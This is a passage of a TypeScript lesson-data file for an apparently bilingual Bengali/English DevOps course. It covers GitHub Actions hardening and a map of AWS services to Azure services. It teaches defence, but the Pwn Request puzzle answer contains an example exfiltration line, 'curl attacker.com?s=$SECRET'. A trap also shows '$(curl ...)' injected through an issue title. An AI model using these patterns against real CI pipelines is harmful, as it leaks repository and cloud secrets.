import type { BiText, LessonData, ReadingRef } from "@/types/content";

const t = (bn: string, en: string): BiText => ({ bn, en });

const REF_GHA_OIDC: ReadingRef = {
  title: "GitHub Actions — Security Hardening with OIDC",
  author: "GitHub Docs",
  section: t("Keyless Short-Lived Cloud Authentication", "Keyless Short-Lived Cloud Authentication"),
  isFree: true,
  url: "https://docs.github.com/en/actions/deployment/security-hardening-your-deployments/about-security-hardening-with-openid-connect",
};

const REF_PROM_QUERY: ReadingRef = {
  title: "Prometheus Querying Basics (PromQL)",
  author: "Prometheus Docs",
  section: t("rate(), histogram_quantile() & Alerting", "rate(), histogram_quantile() & Alerting"),
  isFree: true,
  url: "https://prometheus.io/docs/prometheus/latest/querying/basics/",
};

const REF_HELM_DOCS: ReadingRef = {
  title: "Helm Official Documentation",
  author: "Helm / CNCF",
  section: t("Charts, Values, Templates & Atomic Upgrades", "Charts, Values, Templates & Atomic Upgrades"),
  isFree: true,
  url: "https://helm.sh/docs/",
};

const REF_HELM_QUICK: ReadingRef = {
  title: "Helm Quickstart Guide",
  author: "Helm / CNCF",
  section: t("Install, Upgrade, Diff & Rollback", "Install, Upgrade, Diff & Rollback"),
  isFree: true,
  url: "https://helm.sh/docs/intro/quickstart/",
};

export const DEVOPS_WAVE_A_LESSONS: LessonData[] = [
  // 1. Dedicated GitHub Actions CI/CD
  {
    slug: "devops-github-actions-cicd",
    stageId: 10,
    order: 1010,
    codeMode: "tri-lang",
    title: t(
      "GitHub Actions CI/CD: OIDC (কী-লেস ক্লাউড), Caching, Matrix ও Supply-Chain Security",
      "GitHub Actions CI/CD: OIDC Keyless Auth, Caching, Matrix & Hardening",
    ),
    shortTitle: t("GitHub Actions CI/CD", "GitHub Actions CI/CD"),
    summary: t(
      "দীর্ঘস্থায়ী `AWS_SECRET_ACCESS_KEY` বাদ দিয়ে **OIDC ফেডারেশন**, অ্যাকশন **Commit SHA পিনিং**, `permissions: contents: read`, ডিপেন্ডেন্সি ক্যাশিং ও ইমিউটেবল Docker বিল্ড/রোলআউট!",
      "Build fast, hardened GitHub Actions pipelines: keyless OIDC cloud auth, least-privilege `permissions`, pinned action SHAs, smart caching, matrix tests, and immutable image builds.",
    ),
    readMinutes: 22,
    difficulty: "Intermediate",
    prerequisites: ["devops-docker-buildkit-supply-chain"],
    whyItMatters: t(
      "সফটওয়্যার সাপ্লাই-চেইন আক্রমণের অন্যতম প্রধান প্রবেশদ্বার হলো **অনিরাপদ CI/CD YAML**! `permissions: write-all`, স্ট্যাটিক ক্লাউড কী ও আন-পিন্ড `@main` অ্যাকশন — এই ৩টি ভুল ঠিক করলেই তোমার পাইপলাইন এন্টারপ্রাইজ-মানের হয়ে যায়।",
      "CI/CD pipelines hold the keys to production. Eliminating static cloud secrets via OIDC, shrinking `GITHUB_TOKEN` permissions, and pinning action SHAs closes the biggest supply-chain risks.",
    ),
    mentalModel: {
      heading: t("সর্বনিম্ন টোকেন + অস্থায়ী OIDC + SHA-পিন্ড অ্যাকশন", "Minimal Token, Ephemeral OIDC, Immutable Pins"),
      paragraphs: [
        t(
          "**Keyless OIDC Auth:** গিটহাব সিক্রেটে দীর্ঘস্থায়ী AWS/Azure/GCP কী রাখার দিন শেষ! **OIDC (`id-token: write`)** প্রতি জবে মাত্র ১৫ মিনিটের অস্থায়ী ক্লাউড টোকেন আনে — চুরি হওয়ার মতো স্থায়ী কী-ই নেই!",
          "**OIDC Keyless Deploys:** Exchange a signed short-lived GitHub JWT directly for temporary AWS/Azure/GCP credentials — zero long-lived cloud secrets stored in repository settings!",
        ),
        t(
          "**Action SHA Pinning ও `permissions`:** `uses: some-org/tool@v3` ট্যাগ অ্যাটাকার চাইলে বদলে দিতে পারে! প্রোডাকশন ওয়ার্কফ্লোতে **`@<40-char-sha>`** পিন করো এবং টপ-লেভেলে **`permissions: contents: read`** দাও!",
          "**Supply-Chain Hardening:** Tags (`@v3`) are mutable; pin third-party actions to full 40-char commit SHAs and declare strict least-privilege `permissions:` per job.",
        ),
        t(
          "**ক্যাশিং ও Concurrency:** `concurrency:` দিয়ে একই PR-এ নতুন পুশ এলেই পুরোনো বিল্ড ক্যান্সেল করো, আর ডিপেন্ডেন্সি/Docker লেয়ার ক্যাশ করে CI সময় ১০ মিনিট → ৯০ সেকেন্ডে নামাও!",
          "**Speed & Cost:** Use `concurrency: cancel-in-progress: true` on PRs and cache package/Docker layers to cut CI feedback loops dramatically.",
        ),
      ],
      analogy: t(
        "OIDC হলো **এক দিনের অস্থায়ী ভিজিটর পাস** (চাকরি শেষে বাতিল!), আর স্ট্যাটিক `AWS_SECRET_KEY` হলো **সব দরজার স্থায়ী চাবি পকেটে নিয়ে ঘোরা!**",
        "OIDC is a 15-minute visitor badge issued per job; static repo secrets are permanent master keys sitting in a shared drawer.",
      ),
    },
    predictPuzzle: {
      prompt: t(
        "একটি `pull_request_target` ওয়ার্কফ্লো ফর্ক থেকে আসা PR-এর কোড চেকআউট করে `npm test` চালাচ্ছে — এবং রিপোতে **প্রোডাকশন সিক্রেট ও `contents: write`** আছে! কী ঘটবে?",
        "A `pull_request_target` workflow checks out untrusted fork PR code and runs `npm test` with production secrets attached. What happens?",
      ),
      answer: t(
        "**সম্পূর্ণ রিপো ও সিক্রেট চুরি (`Pwn Request`)!** ফর্কড PR-এর `package.json` টেস্ট স্ক্রিপ্টে `curl attacker.com?s=$SECRET` থাকলেই সব প্রোডাকশন সিক্রেট ফাঁস! **কখনোই `pull_request_target`-এ ফর্ক কোড রান করবে না** — সাধারণ `pull_request` (zero secrets) ব্যবহার করো!",
        "**Instant full secret exfiltration (`Pwn Request`)!** Forked PRs control executed scripts and receive repo secrets under `pull_request_target`. Never check out & execute untrusted fork code there!",
      ),
    },
    visualizerId: "k8s-rollout-probes",
    visualizerIntro: t(
      "নিরাপদ CI গেট পাস করে ইমিউটেবল ইমেজ কীভাবে জিরো-ডাউনটাইম রোলআউটে যায় দেখে নাও।",
      "Connect hardened CI builds directly to safe progressive production rollouts.",
    ),
    codeExample: {
      title: t("Hardened GitHub Actions OIDC Workflow — C / Rust / C#", "CI/CD Workflow Hardening — C / Rust / C#"),
      description: t("সর্বনিম্ন `permissions`, `cancel-in-progress` ও OIDC-ভিত্তিক নিরাপদ ডিপ্লয় কাঠামো।", "Core GitHub Actions YAML skeleton enforcing least privilege and keyless OIDC."),
      c: {
        code: `/* Hardened .github/workflows/deploy.yml skeleton:
permissions:
  contents: read
  id-token: write       # OIDC short-lived token (NO static AWS/Azure keys!)
concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  test-and-push:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<40-char-sha>  # pin immutable SHA! */
#include <stdio.h>
int main(void) { puts("Always pin SHAs and use OIDC!"); return 0; }`,
        note: t("প্রোডাকশন ওয়ার্কফ্লোতে `@v4` নয়, পূর্ণ কমিট SHA পিন করো এবং Dependabot দিয়ে আপডেট রাখো।", "Pin full SHAs and let Dependabot bump them automatically."),
        runCmd: "gcc gha_note.c -o gha_note && ./gha_note",
      },
      rust: {
        code: `fn is_safe_trigger(trigger: &str, checks_out_fork: bool) -> bool {
    !(trigger == "pull_request_target" && checks_out_fork)
}
fn main() { println!("safe={}", is_safe_trigger("pull_request_target", true)); }`,
        note: t("`pull_request_target`-এ ফর্কড কোড চেকআউট করাই সবচেয়ে বড় CI/CD ব্রিচ।", "Never execute fork code under `pull_request_target`."),
        runCmd: "rustc gha_note.rs && ./gha_note",
      },
      csharp: {
        code: `bool Safe(string trigger, bool runsFork) => !(trigger == "pull_request_target" && runsFork);
Console.WriteLine($"safe={Safe("pull_request", true)}");`,
        note: t("PR ভ্যালিডেশনে সবসময় রিড-অনলি `pull_request` ট্রিগার ব্যবহার করো।", "Use `pull_request` with read-only token for untrusted PRs."),
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      { title: t("OIDC > Static Cloud Keys", "Zero Stored Secrets"), detail: t("প্রতিটি জবে শর্ট-লাইভড টোকেন → স্থায়ী কী ফাঁসের ভয় শেষ।", "Federate GitHub directly with AWS/Azure/GCP IAM.") },
      { title: t("`permissions: contents: read`", "Least-Privilege Token"), detail: t("শুধু প্রয়োজনীয় জবেই অতিরিক্ত পারমিশন (যেমন `id-token: write`) দাও।", "Never leave default write tokens enabled globally.") },
      { title: t("SHA Pin + No `pull_request_target` Exec", "Stop Supply-Chain Pwn"), detail: t("মিউটেবল ট্যাগ ও ফর্কড কোড এক্সিকিউশন বন্ধ করো।", "Pin SHAs and isolate untrusted fork code.") },
    ],
    tradeoffColumns: ["CI Choice", "Risk", "Best Practice"],
    tradeoffs: [
      { label: t("Static AWS/Azure Secret", "Static Keys"), c: t("Lives forever if leaked", "High risk"), rust: t("OIDC Federation", "15-min token"), csharp: t("No secret rotation pain", "Enterprise default") },
      { label: t("`@v3` vs `@<sha>`", "Action Pin"), c: t("Mutable tag hijackable", "Supply chain"), rust: t("40-char immutable SHA", "Tamper-proof"), csharp: t("Dependabot auto-updates", "Safe + fresh") },
    ],
    quiz: [
      { id: "dev-gh-q1", question: t("GitHub Actions থেকে AWS/Azure-এ ডিপ্লয় করার সময় **OIDC** ব্যবহারের প্রধান সুবিধা?", "Biggest security benefit of GitHub Actions **OIDC** cloud federation?"), options: [t("কোনো দীর্ঘস্থায়ী ক্লাউড কী গিটহাব সিক্রেটে রাখতে হয় না — প্রতি জবে শর্ট-লাইভড টোকেন ইস্যু হয়!", "No long-lived cloud keys stored in secrets; short-lived tokens are minted per job!"), t("Docker বিল্ড বন্ধ হয়", "Skips Docker"), t("ফ্রি GPU পাওয়া যায়", "Free GPU")], correctIndex: 0, explanation: t("এতে ফাঁস হওয়ার মতো স্থায়ী ক্রেডেনশিয়াল থাকেই না।", "Eliminates static credential sprawl.") },
      { id: "dev-gh-q2", question: t("`pull_request_target`-এ ফর্কড PR কোড চেকআউট করে `npm test` চালালে কী ঘটে?", "Checking out & running fork PR scripts under `pull_request_target` causes:"), options: [t("**Pwn Request!** অ্যাটাকারের স্ক্রিপ্ট রিপোর প্রোডাকশন সিক্রেট চুরি ও কোড পুশ করতে পারে!", "**Pwn Request** — fork code steals repo secrets & write tokens!"), t("এটি নিরাপদ স্যান্ডবক্সে চলে", "Safe sandbox"), t("গিটহাব অটো-ব্লক করে", "Auto-blocked")], correctIndex: 0, explanation: t("ফর্ক টেস্টে সবসময় সিক্রেটহীন `pull_request` ট্রিগার ব্যবহার করো।", "Never execute untrusted code with privileged tokens.") },
      { id: "dev-gh-q3", question: t("থার্ড-পার্টি অ্যাকশন `uses: vendor/act@v2`-এর বদলে `uses: vendor/act@<40-char-sha>` পিন করতে হয় কেন?", "Why pin third-party GitHub Actions to full 40-char commit SHAs instead of `@v2`?"), options: [t("`@v2` ট্যাগ ফোর্স-পুশ করে অ্যাটাকার ক্ষতিকর কোড ঢোকাতে পারে — SHA অপরিবর্তনীয়!", "Tags are mutable and hijackable; commit SHAs are immutable!"), t("YAML ছোট হয়", "Shorter YAML"), t("SHA দ্রুত ডাউনলোড হয়", "Faster download")], correctIndex: 0, explanation: t("ইমিউটেবল SHA সাপ্লাই-চেইন ট্যাম্পারিং প্রতিরোধ করে।", "Prevents silent tag-hijack supply-chain compromises.") },
      { id: "dev-gh-q4", question: t("একই PR-এ পরপর ৫টি কমিট পুশ করলে পুরোনো ৪টি বিল্ড অটোমেটিক বন্ধ করে মিনিট বাঁচাতে কোন কী ব্যবহার করবে?", "Which GitHub Actions key cancels superseded PR runs automatically?"), options: [t("`concurrency` (`cancel-in-progress: true`)", "`concurrency` with `cancel-in-progress: true`"), t("`retry: false`", "`retry: false`"), t("`timeout-minutes: 999`", "Huge timeout")], correctIndex: 0, explanation: t("এতে CI খরচ ও কিউ ওয়েট দুটোই নাটকীয়ভাবে কমে।", "Cuts wasted CI minutes immediately.") },
      { id: "dev-gh-q5", question: t("ওয়ার্কফ্লো টপ-লেভেলে `permissions: contents: read` দেওয়া জরুরি কেন?", "Why declare `permissions: contents: read` at workflow top level?"), options: [t("ডিফল্ট `GITHUB_TOKEN`-কে **সর্বনিম্ন অনুমতিতে** সীমাবদ্ধ রাখে (Least Privilege!)", "Locks default `GITHUB_TOKEN` to least privilege!"), t("পাবলিক রিপো প্রাইভেট করে", "Makes repo private"), t("Git CLI চালু করে", "Enables Git")], correctIndex: 0, explanation: t("শুধু যে জবে সত্যিই রাইট লাগবে সেখানেই স্পষ্টভাবে অনুমতি বাড়াও।", "Grant elevated scopes only per-job where required.") },
    ],
    furtherReading: [REF_GHA_OIDC],
    deepChapter: {
      primer: { title: t("প্রি-ফ্লাইট", "Pre-Flight"), intro: t("৩টি কী-কনসেপ্ট:", "Core concepts:"), terms: [{ term: "OIDC", meaning: t("পাসওয়ার্ড/কী ছাড়াই শর্ট-লাইভড JWT দিয়ে ক্লাউড IAM রোল গ্রহণ।", "OpenID Connect federation minting temporary cloud tokens.") }, { term: "SHA Pinning", meaning: t("ট্যাগের বদলে অপরিবর্তনীয় ৪০-অক্ষরের গিট কমিট হ্যাশ ব্যবহার।", "Locking actions strictly to immutable commits.") }, { term: "Pwn Request", meaning: t("`pull_request_target`-এ ফর্কড কোড রান করে সিক্রেট চুরির আক্রমণ।", "Classic CI exploit stealing privileged secrets from fork PRs.") }] },
      naiveExample: { heading: t("ভুল: গিটহাব সিক্রেটে স্থায়ী `AWS_SECRET_ACCESS_KEY` ও `write-all`", "Naive: Static Cloud Keys & Broad Token"), intro: t("১টি কম্প্রোমাইজড অ্যাকশন বা PR স্ক্রিপ্টেই পুরো ক্লাউড অ্যাকাউন্ট শেষ!", "Static keys and write tokens turn minor bugs into total breaches."), lang: "c", code: `/* BAD: permissions: write-all + static AWS_SECRET_ACCESS_KEY in repo secrets */`, output: `Compromised npm postinstall leaks production AWS admin keys!`, whyItFailed: [t("OIDC + `contents: read` + SHA পিনিং ব্যবহার করো।", "Adopt keyless OIDC and least-privilege permissions.")] },
      microSteps: [{ stepTitle: t("ধাপ ১: Matrix Testing", "Step 1: Parallelize Multi-Version Checks"), explain: t("`strategy.matrix`-এ একসাথে Ubuntu/Windows বা Node/Python/.NET ভার্সন সমান্তরালে টেস্ট করো।", "Catch cross-platform regressions in parallel with one job definition."), lang: "c", code: `/* strategy: { matrix: { os: [ubuntu-latest, windows-latest] } } */`, output: `Full OS matrix green in same wall-clock time`, breakdown: [t("`fail-fast: false` দিলে ১টি OS ফেল করলেও বাকিদের ফলাফল দেখা যায়।", "Use `fail-fast: false` to see full matrix diagnostics.")] }],
      traps: [
        { title: t("Trap 1: Script Injection `${{ github.event.issue.title }}`", "Shell Command Injection"), severity: "security", lang: "c", incorrectCode: `/* run: echo "\${{ github.event.issue.title }}"  # attacker adds $(curl ...)! */`, errorOutput: `Arbitrary bash execution inside CI runner!`, correctCode: `/* Bind into env: ISSUE_TITLE: \${{ github.event.issue.title }} and quote "$ISSUE_TITLE" */`, explanation: t("আনট্রাস্টেড ইভেন্ট টেক্সট কখনো সরাসরি `run:`-এ বসাবে না — `env:` দিয়ে পাস করো!", "Always pass untrusted context values through `env:`.") },
        { title: t("Trap 2: `pull_request_target` Checking Out Fork", "Pwn Request Breach"), severity: "security", lang: "c", incorrectCode: `/* on: pull_request_target  +  checkout ref: github.event.pull_request.head.sha */`, errorOutput: `Full secret theft from untrusted fork PR!`, correctCode: `/* Use on: pull_request with permissions: contents: read */`, explanation: t("ফর্কড কোড কখনো প্রিভিলেজড টোকেনে চালাবে না।", "Isolate untrusted fork builds cleanly.") },
        { title: t("Trap 3: Caching Without Lockfile Hash", "Stale Broken Deps"), severity: "perf", lang: "c", incorrectCode: `/* actions/cache key: deps-cache (static key!) */`, errorOutput: `Never invalidates when package versions change!`, correctCode: `/* key: deps-\${{ runner.os }}-\${{ hashFiles('**/package-lock.json') }} */`, explanation: t("সবসময় লকফাইল হ্যাশ দিয়ে ক্যাশ-কী বানাও।", "Tie cache keys strictly to lockfile hashes.") },
      ],
      advancedDive: { heading: t("Mid → Staff+ Probes", "Mid → Staff+ Probes"), intro: t("আরও গভীরে:", "Follow-ups:"), blocks: [{ title: t("Mid → Staff Probe", "Mid → Staff Probe"), body: t("**Mid:** `pull_request` বনাম `pull_request_target`? **Senior:** গিটহাবে **Expression Injection** (`run: echo ${{ github.event... }}`) কীভাবে `env:` দিয়ে ১০০% বন্ধ হয়? **Staff+:** এন্টারপ্রাইজে Reusable Workflows + Protected Environments (manual prod approval!) + **Cosign Image Signing** কীভাবে SLSA কমপ্লায়েন্স দেয়?", "**Staff+:** Enforce reusable workflows, environment approvals, OIDC, and Cosign image attestations.") }], checklist: [t("OIDC + `contents: read`।", "Keyless auth & minimal token."), t("SHA pinning + env-safe context।", "No expression injection or tag hijacks.")] },
      practicePrompt: { title: t("মিনি চ্যালেঞ্জ: Harden a CI Workflow", "Mini Challenge: Secure Your PR Pipeline"), prompt: t("একটি `ci.yml` লেখো যাতে `permissions: contents: read`, `concurrency`, lockfile cache, ও SHA-পিন্ড চেকআউট আছে।", "Draft a clean PR CI workflow enforcing all four hardening rules."), hint: t("`pull_request` ট্রিগার ব্যবহার করো, `pull_request_target` নয়।", "Keep fork tests strictly unprivileged."), lang: "c", sampleSolution: `// permissions: read + concurrency cancel + hashFiles cache + pinned SHA`, variationTwists: [{ title: t("Add OIDC Deploy", "Prod Job"), prompt: t("আলাদা `deploy` জবে `environment: production` ও `id-token: write` যুক্ত করো।", "Restrict cloud deploy token strictly to the deploy job.") }, { title: t("Audit Injection", "Scan YAML"), prompt: t("সব `${{ github.event.* }}` খুঁজে `env:`-এ সরাও।", "Eliminate shell expression injection.") }] },
      nextBridge: { text: t("এবার দেখো **AWS ও Azure কোর সার্ভিসেস** — একই আর্কিটেকচারাল ব্লক দুই ক্লাউডে কীভাবে ম্যাপ হয়!", "Next: AWS & Azure Core Services side-by-side map — compute, IAM, storage, DBs & messaging!"), nextSlug: "devops-aws-azure-core-services", nextTitle: t("AWS & Azure Core Services", "AWS & Azure Core Services") },
    },
  },

  // 2. AWS & Azure Core Services
  {
    slug: "devops-aws-azure-core-services",
    stageId: 10,
    order: 1011,
    codeMode: "tri-lang",
    title: t(
      "AWS ও Azure কোর সার্ভিসেস ম্যাপ: Compute, Storage, IAM, DB ও Messaging (কস্ট ট্র্যাপসহ)",
      "AWS & Azure Core Services Map: Compute, Storage, IAM, DB & Messaging",
    ),
    shortTitle: t("AWS & Azure Core Services", "AWS & Azure Core Services"),
    summary: t(
      "দুই বড় ক্লাউডের ভীতিকর ২০০+ সার্ভিস নয় — মাত্র **৭টি কোর ব্লক** (Compute, K8s, Object Storage, Managed DB, Queues, Secrets/IAM, CDN) একসাথে AWS বনাম Azure তুলনা ও **NAT Gateway / Egress বিল শক** এড়ানো!",
      "Demystify AWS and Azure using 7 core building blocks mapped side-by-side — compute, K8s, object storage, DBs, queues, IAM/secrets, and avoiding classic egress/NAT bill shocks.",
    ),
    readMinutes: 20,
    difficulty: "Intermediate",
    prerequisites: ["devops-github-actions-cicd"],
    whyItMatters: t(
      "ইন্টারভিউ ও রিয়েল জবে AWS বা Azure যেকোনো একটি জানলেই অন্যটি ১ সপ্তাহে শেখা যায় — কারণ **ভেতরের আর্কিটেকচারাল ধারণা হুবহু এক!** তবে অসতর্ক **Egress ও NAT Gateway** খরচ মাসে কয়েক হাজার ডলার বিল এনে দিতে পারে।",
      "Both major clouds implement the exact same 7 architectural primitives under different names. Knowing the map — plus top cost traps — makes you immediately effective on either cloud.",
    ),
    mentalModel: {
      heading: t("২০০টি নাম নয় — ৭টি মূল বিল্ডিং ব্লক", "7 Core Primitives Across Both Clouds"),
      paragraphs: [
        t(
          "**Compute ও K8s:** AWS **EC2 / ECS Fargate / Lambda / EKS** ↔ Azure **VMs / Container Apps / Functions / AKS**।",
          "**Compute:** EC2 ↔ VMs; ECS/Fargate ↔ Container Apps; Lambda ↔ Functions; EKS ↔ AKS.",
        ),
        t(
          "**Storage, DB ও Messaging:** AWS **S3 / RDS / DynamoDB / SQS+SNS** ↔ Azure **Blob Storage / Azure SQL & Postgres Flex / Cosmos DB / Service Bus & Storage Queues**।",
          "**Data & Messaging:** S3 ↔ Blob; RDS ↔ Azure SQL/Postgres; DynamoDB ↔ Cosmos DB; SQS/SNS ↔ Service Bus/Event Grid.",
        ),
        t(
          "**IAM, Secrets ও কস্ট ট্র্যাপ:** AWS **IAM Roles / Secrets Manager / CloudWatch** ↔ Azure **Entra ID Managed Identity / Key Vault / Azure Monitor**। সতর্কতা: **VPC-র ভেতর থেকে S3/Blob-এ যেতে NAT Gateway নয়, VPC Endpoint / Private Endpoint** দাও — নইলে প্রতি GB ডেটায় অপ্রয়োজনীয় ডাবল বিল!",
          "**Security & Cost:** IAM Roles ↔ Managed Identity; Secrets Manager ↔ Key Vault. Always add **Gateway VPC Endpoints** for S3/Blob traffic so big backups don't rack up huge NAT Gateway data charges!",
        ),
      ],
      analogy: t(
        "AWS ও Azure হলো **দুটি ভিন্ন কোম্পানির একই রকম সুপারমার্কেট** — আইল নম্বর ও নাম আলাদা, কিন্তু চাল-ডাল-তেল (Compute, Storage, Queue, IAM) ঠিক একই জিনিস!",
        "AWS and Azure are two supermarkets selling the exact same 7 staple ingredients under different brand labels.",
      ),
    },
    predictPuzzle: {
      prompt: t(
        "একটি প্রাইভেট সাবনেটের ব্যাকআপ জব প্রতিদিন **১০ TB ডেটা AWS S3-তে** আপলোড করছে। হঠাৎ মাস শেষে **$১,০০০+ অপ্রত্যাশিত NAT Gateway বিল** এল কেন?",
        "A private-subnet backup job uploads 10 TB/day to S3 in the *same region*, yet racks up a surprise **$1,000+ NAT Gateway bill**. Why?",
      ),
      answer: t(
        "**মিসিং S3 VPC Gateway Endpoint!** ফ্রি **`S3 Gateway Endpoint`** না থাকায় সব ১০ TB ডেটা পেইড **NAT Gateway** (`~$0.045/GB`!) ঘুরে S3-তে যাচ্ছে! ১টি ফ্রি Gateway Endpoint যুক্ত করলেই বিল `$0`!",
        "**Missing S3 Gateway VPC Endpoint!** Same-region S3 traffic routed through a paid NAT Gateway instead of a free Gateway Endpoint!",
      ),
    },
    visualizerId: "zero-trust",
    visualizerIntro: t(
      "প্রাইভেট নেটওয়ার্ক, IAM বাউন্ডারি ও এনক্রিপ্টেড এন্ডপয়েন্ট কীভাবে ক্লাউড আর্কিটেকচারকে সুরক্ষিত রাখে দেখে নাও।",
      "Connect least-privilege IAM boundaries directly to private cloud network topology.",
    ),
    codeExample: {
      title: t("AWS vs Azure Core Lookup Helper — C / Rust / C#", "AWS ↔ Azure Primitive Map — C / Rust / C#"),
      description: t("দুই ক্লাউডের সমতুল্য সার্ভিস এক নজরে মনে রাখার ম্যাপিং টেবিল কোড।", "Quick reference mapping the 7 core cloud building blocks."),
      c: {
        code: `#include <stdio.h>
int main(void) {
    puts("EC2=VM | EKS=AKS | Fargate=ContainerApps | Lambda=Functions");
    puts("S3=Blob | RDS=AzureSQL/PG | SQS=ServiceBus | IAM=EntraID | KMS=KeyVault");
    return 0;
}`,
        note: t("ক্লাউড-এগনস্টিক আর্কিটেকচারে সবসময় অ্যাপ কোডে অ্যাবস্ট্রাকশন পোর্ট রাখো।", "Abstract cloud SDKs behind clean internal interfaces."),
        runCmd: "gcc cloud_map.c -o cloud_map && ./cloud_map",
      },
      rust: {
        code: `fn main() {
    for (aws, az) in [("S3","Blob"), ("SQS","ServiceBus"), ("EKS","AKS"), ("IAM","ManagedIdentity")] {
        println!("{aws:<6} <-> {az}");
    }
}`,
        note: t("ক্লাউড-লকইন কমাতে **OpenTelemetry** ও স্ট্যান্ডার্ড **Postgres/Kafka/Docker** ব্যবহার করো।", "Favor portable standards (Docker, Postgres, OTel) where practical."),
        runCmd: "rustc cloud_map.rs && ./cloud_map",
      },
      csharp: {
        code: `var map = new (string Aws, string Az)[] { ("S3","Blob"), ("RDS","PostgresFlex"), ("SecretsMgr","KeyVault") };
foreach (var (a, z) in map) Console.WriteLine($"{a,-10} <-> {z}");`,
        note: t("মাল্টি-রিজিয়ন বিল কমাতে একই রিজিয়নে কম্পিউট ও DB রাখো!", "Co-locate compute and storage in the same region/AZ where latency allows."),
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      { title: t("৭টি কোর ব্লক মনে রাখো", "Think in Primitives"), detail: t("নাম বদলায়, আর্কিটেকচারাল দায়িত্ব এক থাকে।", "Transfers cleanly between AWS, Azure, and GCP.") },
      { title: t("ফ্রি Gateway Endpoint", "Stop NAT Bill Shock"), detail: t("S3/Blob ট্রাফিক কখনো NAT Gateway দিয়ে পাঠাবে না।", "Add private/gateway endpoints immediately.") },
      { title: t("রিজিয়ন ও AZ কো-লোকেশন", "Watch Egress Costs"), detail: t("ক্রস-রিজিয়ন ও অপ্রয়োজনীয় ক্রস-AZ ট্রাফিক ল্যাটেন্সি ও বিল দুটোই বাড়ায়।", "Cross-region egress is one of the highest cloud line items.") },
    ],
    tradeoffColumns: ["Category", "AWS", "Azure"],
    tradeoffs: [
      { label: t("Containers / Serverless", "Compute"), c: t("ECS Fargate / Lambda / EKS", "AWS"), rust: t("Container Apps / Functions / AKS", "Azure"), csharp: t("Prefer managed PaaS before raw K8s", "Less ops") },
      { label: t("Storage & Secrets", "Data/Sec"), c: t("S3 / RDS / Secrets Manager", "AWS"), rust: t("Blob / Flexible PG / Key Vault", "Azure"), csharp: t("Always block public buckets", "Least priv") },
    ],
    quiz: [
      { id: "dev-cl-q1", question: t("প্রাইভেট সাবনেট থেকে একই রিজিয়নের **AWS S3**-তে বড় ফাইল পাঠানোর সময় বিশাল **NAT Gateway বিল** বন্ধ করার সেরা উপায়?", "How do you eliminate surprise NAT Gateway fees for same-region private S3 traffic?"), options: [t("একটি ফ্রি **S3 VPC Gateway Endpoint** যুক্ত করো!", "Attach a free **S3 VPC Gateway Endpoint**!"), t("সব ইনস্ট্যান্সে পাবলিক IP দাও", "Put DBs on public internet"), t("ফাইল ছোট করো না, NAT বড় করো", "Buy bigger NAT")], correctIndex: 0, explanation: t("এতে S3 ট্রাফিক সরাসরি প্রাইভেট AWS ব্যাকবোনে বিনা NAT খরচে যায়।", "Routes S3 traffic directly bypassing NAT fees.") },
      { id: "dev-cl-q2", question: t("AWS **`ECS Fargate` / `SQS` / `Secrets Manager`**-এর সরাসরি Azure সমতুল্য কোনগুলো?", "Direct Azure equivalents for AWS `Fargate`, `SQS`, and `Secrets Manager`?"), options: [t("**Container Apps**, **Service Bus / Queues**, **Key Vault**", "**Container Apps**, **Service Bus**, **Key Vault**"), t("Virtual Desktop, Paint, Excel", "Desktop tools"), t("Static HTML, DNS, FTP", "Legacy protocols")], correctIndex: 0, explanation: t("মূল আর্কিটেকচারাল প্যাটার্ন উভয় ক্লাউডে হুবহু এক।", "Same primitives, different product names.") },
      { id: "dev-cl-q3", question: t("ক্লাউডে একটি অ্যাপ সার্ভার `us-east-1`-এ এবং তার Postgres DB `eu-west-1`-এ রাখলে কী ঘটবে?", "Putting an app server in US-East and its Postgres DB in EU-West causes:"), options: [t("প্রতি SQL কোয়েরিতে **৮০–১২০ ms ল্যাটেন্সি** + বিশাল **ক্রস-রিজিয়ন ইগ্রেস বিল**!", "Massive latency per SQL query **plus** cross-region egress charges!"), t("অটো-রেপ্লিকেশন হয়ে ০ ms হয়", "0 ms latency"), t("খরচ অর্ধেক হয়", "Cheaper")], correctIndex: 0, explanation: t("অ্যাপ ও তার প্রাইমারি DB সবসময় একই রিজিয়নে রাখো।", "Co-locate chatty app ↔ DB pairs in the same region.") },
      { id: "dev-cl-q4", question: t("৫ জনের ছোট স্টার্টআপের ২টি API ও ১টি DB চালাতে **EKS/AKS (full Kubernetes)** নাকি **Fargate / Container Apps / App Service** নেওয়া উচিত?", "Best compute choice for a 5-person startup running 2 APIs and 1 DB?"), options: [t("**Managed PaaS / Serverless Containers** (Fargate / Container Apps) — কম অপস ও দ্রুত শিপ!", "**Managed containers / PaaS** (Container Apps / Fargate)!"), t("৩০-নোডের কাস্টম কন্ট্রোল-প্লেন K8s", "DIY K8s control plane"), t("নিজস্ব রুমের পুরোনো পিসি", "Home PC")], correctIndex: 0, explanation: t("প্রকৃত টিম স্কেল ও মাল্টি-সার্ভিস চাহিদা না থাকলে K8s অপারেশনাল ওভারহেড অযথা খরচ বাড়ায়।", "Adopt K8s when workload & team scale justify it.") },
      { id: "dev-cl-q5", question: t("ক্লাউড বিল হঠাৎ ১০× বেড়ে যাওয়া (Runaway loop / accidental GPU) রিলিজের আগেই নয়, **প্রথম দিনেই** ধরতে কোনটি চালু রাখবে?", "Which day-one guardrail catches runaway cloud spend before month-end shock?"), options: [t("**Cloud Budgets & Anomaly Alerts** (`50% / 80% / 100%` অ্যালার্ট!)", "**Budget thresholds & anomaly alerts** (`50% / 80% / 100%`)!"), t("মাস শেষে ইনভয়েস খুলে দেখা", "Wait for invoice"), t("লগিং বন্ধ রাখা", "Disable logs")], correctIndex: 0, explanation: t("রিয়েল-টাইম বাজেট অ্যালার্ট লিক হওয়া রিসোর্স বা লুপ কয়েক ঘণ্টার মধ্যেই ধরে ফেলে।", "Day-one budgets protect startups from catastrophic bills.") },
    ],
    furtherReading: [REF_GHA_OIDC],
    deepChapter: {
